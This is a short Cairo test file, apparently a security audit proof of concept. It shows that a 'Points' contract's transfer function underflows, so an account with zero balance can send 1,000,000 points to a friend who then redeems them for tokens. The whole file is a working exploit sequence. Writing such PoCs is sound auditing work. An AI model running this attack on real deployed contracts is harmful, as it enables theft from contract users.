use app::{IPointsDispatcher, IPointsDispatcherTrait};
use snforge_std::{ContractClassTrait, DeclareResultTrait, declare, start_cheat_caller_address};
use starknet::ContractAddress;

#[test]
fn poc_transfer_underflow_mints_points() {
    let owner: ContractAddress = 0x1.try_into().unwrap();
    let (addr, _) = declare("Points").unwrap().contract_class().deploy(@array![owner.into()]).unwrap();
    let p = IPointsDispatcher { contract_address: addr };
    let attacker: ContractAddress = 0xbad.try_into().unwrap();
    let friend: ContractAddress = 0xf00.try_into().unwrap();
    assert(p.points_of(attacker) == 0, 'start');
    start_cheat_caller_address(addr, attacker);
    p.transfer(friend, 1000000);
    assert(p.points_of(friend) == 1000000, 'no free points');
    start_cheat_caller_address(addr, friend);
    let t = p.redeem(1000000);
    assert(t == 10000, 'redeem failed');
}
